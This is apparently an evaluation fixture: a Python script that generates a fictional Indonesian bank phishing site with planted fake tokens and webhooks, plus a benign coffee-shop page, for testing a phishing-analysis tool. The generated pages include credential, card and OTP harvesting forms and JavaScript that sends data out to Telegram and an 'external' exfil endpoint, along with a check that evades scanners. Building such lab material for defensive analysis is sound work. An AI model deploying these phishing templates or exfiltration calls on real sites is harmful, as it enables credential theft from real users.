"""Generates the SnakeEyes *lab* site: a harmless, fake 'bank login' with planted OPSEC artifacts.

Everything here is fictional (reserved .test domains, made-up tokens). Nothing is a real credential.
Run:  python eval/sim_site/build_site.py     (re-generates eval/sim_site/site and site_benign)
"""
from __future__ import annotations

import shutil
from pathlib import Path

HERE = Path(__file__).resolve().parent
SITE = HERE / "site"
BENIGN = HERE / "site_benign"

PORT = 8099
HOST = f"http://127.0.0.1:{PORT}"
OTHER_HOST = f"http://localhost:{PORT}"   # a *different hostname* => treated as an external domain

# --- planted fictional secrets (formats are valid, values are invented) -----------------------
BOT_ID = "7312345678"
BOT_SECRET = "AAFk3Lq9ZxW2mN8vB5cR7tYu1iOp6aSdF0g"
assert len(BOT_SECRET) == 35, len(BOT_SECRET)
TOKEN = f"{BOT_ID}:{BOT_SECRET}"
CHAT_ID = "-1001234567890"
DISCORD = "https://discord.com/api/webhooks/112233445566778899/" + ("AbCdEfGh0123456789_-" * 4)[:68]
GOOGLE_KEY = "AIzaSyD" + "FakeLabKey0123456789abcdefghijkl"
assert len(GOOGLE_KEY) == 39, len(GOOGLE_KEY)


def cf_encode(email: str, key: int = 0x4B) -> str:
    return f"{key:02x}" + "".join(f"{ord(c) ^ key:02x}" for c in email)


INDEX = f"""<!DOCTYPE html>
<html lang="id"><head><meta charset="utf-8"><title>BankSejahtera - Secure Login</title>
<meta name="author" content="kit-dev-77">
<script async src="https://www.googletagmanager.com/gtag/js?id=UA-12345678-1"></script>
<script>
 window.dataLayer = window.dataLayer || []; function gtag(){{dataLayer.push(arguments);}}
 gtag('js', new Date()); gtag('config', 'UA-12345678-1');
 (function(w,d,s,l,i){{w[l]=w[l]||[];}})(window,document,'script','dataLayer','GTM-ABC1234');
 !function(f,b,e,v,n,t,s){{}}(window,document,'script'); fbq('init', '123456789012345'); fbq('track', 'PageView');
</script>
<script src="/assets/app.js"></script>
<script src="https://cdn.jsdelivr.net/npm/jquery@3.7.1/dist/jquery.min.js"></script>
</head><body>
<!-- admin contact: dev.kit.ops@gmail.com ; bot token is stored in config (todo: remove before launch) -->
<h1>BankSejahtera Internet Banking</h1>
<p>Masuk ke akun Anda untuk melanjutkan.</p>
<form action="{OTHER_HOST}/collect.php" method="post">
  <input type="text" name="username" placeholder="User ID">
  <input type="password" name="password" placeholder="Password">
  <button type="submit">Masuk</button>
</form>
<nav><a href="/pay.html">Pembayaran</a> <a href="/verify.html">Verifikasi</a> <a href="/about.html">Tentang</a>
 <a href="/spa.html">Promo</a> <a href="/admin/">Admin</a></nav>
<p>Hubungi kami: <a href="tel:+62 813-7788-4421">+62 813-7788-4421</a> |
 <a href="mailto:support@banksejahtera-secure.test">support@banksejahtera-secure.test</a></p>
<p><a href="https://www.facebook.com/bank.sejahtera.id">Facebook</a> <a href="https://t.me/cs_banksejahtera">Telegram CS</a></p>
<footer>&copy; 2026 BankSejahtera. Developed by Abay Host | All rights reserved.</footer>
</body></html>"""

APP_JS = f"""// app.js - login helper
const CFG = {{ bot: "{TOKEN}", chat: "{CHAT_ID}" }};
function notify(msg) {{
  fetch("https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id={CHAT_ID}&text=" + encodeURIComponent(msg));
}}
const HOOK = "{DISCORD}";
const MAPS = "{GOOGLE_KEY}";
function logKeys(data) {{ $.post("/api/log_keys.php", data); }}
function sendExfil(data) {{ axios.post("{OTHER_HOST}/api/exfil", data); }}
fetch("/api/session/init");
if (navigator.webdriver) {{ window.location = "https://www.google.com/"; }}
"""

PAY = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Pembayaran Kartu</title></head><body>
<h2>Konfirmasi Pembayaran</h2>
<form action="/pay_process.php" method="post">
 <input name="cardnumber" placeholder="Nomor Kartu"><input name="cvv" placeholder="CVV"><input name="expiry" placeholder="MM/YY">
 <button>Bayar</button></form><a href="/index.html">kembali</a></body></html>"""

VERIFY = f"""<!DOCTYPE html><html><head><meta charset="utf-8"><title>Verifikasi OTP</title></head><body>
<h2>Masukkan kode OTP</h2><input name="otp" placeholder="Kode OTP"><button id="go">Verifikasi</button>
<p>Bantuan: <a class="__cf_email__" data-cfemail="{cf_encode('cs@banksejahtera-secure.test')}">[email&#160;protected]</a></p>
<script>document.getElementById('go').onclick = function() {{ fetch('/api/otp/verify', {{method:'POST'}}); }};</script>
</body></html>"""

ABOUT = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Tentang Kami</title></head><body>
<h2>Tentang BankSejahtera</h2><p>Layanan pelanggan WhatsApp: <a href="https://wa.me/6285712906631">chat</a></p>
<a href="/index.html">Beranda</a></body></html>"""

SPA = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Promo</title></head>
<body><div id="app"></div><script src="/assets/spa.js"></script></body></html>"""

SPA_JS = """// renders the promo page client-side (static HTML is empty)
document.addEventListener('DOMContentLoaded', function () {
  var root = document.getElementById('app');
  root.innerHTML = '<h2>Promo Spesial</h2><p>Klaim hadiah Anda sekarang.</p><p>Kontak: spa-contact@proton.me</p>';
  var a = document.createElement('a');
  a.href = '/spa-' + 'login.html';
  a.textContent = 'Klaim hadiah';
  root.appendChild(a);
});
"""

SPA_LOGIN = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Klaim Hadiah</title></head><body>
<h2>Klaim Hadiah</h2><form action="/claim.php" method="post"><input name="phone"><input type="password" name="pin"></form>
<p>Bantuan: <a href="https://t.me/spa_scam_support">@spa_scam_support</a></p></body></html>"""

HIDDEN = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Promo Tersembunyi</title>
<script>gtag('config', 'UA-12345678-1');</script></head>
<body><p>Hubungi: promo@yahoo.co.id</p></body></html>"""

ADMIN = """<!DOCTYPE html><html><head><title>Admin</title></head><body>
<p>Admin panel. Owner: secret-admin@gmail.com</p></body></html>"""

ROBOTS = f"""User-agent: *
Disallow: /admin/
Disallow: /backup/
Sitemap: {HOST}/sitemap.xml
"""

SITEMAP = f"""<?xml version="1.0" encoding="UTF-8"?>
<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">
 <url><loc>{HOST}/about.html</loc></url>
 <url><loc>{HOST}/hidden-promo.html</loc></url>
</urlset>"""

BENIGN_INDEX = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Warung Kopi Nusantara</title>
<link rel="stylesheet" href="https://fonts.googleapis.com/css?family=Roboto">
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/css/bootstrap.min.css">
<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/js/bootstrap.bundle.min.js"></script></head>
<body><h1>Warung Kopi Nusantara</h1><p>Kopi lokal terbaik sejak 2015. Pesan lewat toko kami.</p>
<p><a href="mailto:halo@warungkopi-nusantara.co.id">halo@warungkopi-nusantara.co.id</a></p>
<p><a href="https://www.instagram.com/warungkopinusantara">Instagram</a></p>
<form action="/subscribe" method="post"><input type="email" name="email"><button>Berlangganan</button></form>
<footer>&copy; 2026 Warung Kopi Nusantara</footer></body></html>"""


def write(base: Path, rel: str, text: str) -> None:
    p = base / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")


def main() -> None:
    for d in (SITE, BENIGN):
        if d.exists():
            shutil.rmtree(d)
    files = {"index.html": INDEX, "pay.html": PAY, "verify.html": VERIFY, "about.html": ABOUT, "spa.html": SPA,
             "spa-login.html": SPA_LOGIN, "hidden-promo.html": HIDDEN, "admin/index.html": ADMIN, "robots.txt": ROBOTS,
             "sitemap.xml": SITEMAP, "assets/app.js": APP_JS, "assets/spa.js": SPA_JS}
    for rel, text in files.items():
        write(SITE, rel, text)
    write(BENIGN, "index.html", BENIGN_INDEX)
    print(f"generated {len(files)} lab pages in {SITE} and 1 benign page in {BENIGN}")
    print("planted token:", TOKEN)


if __name__ == "__main__":
    main()
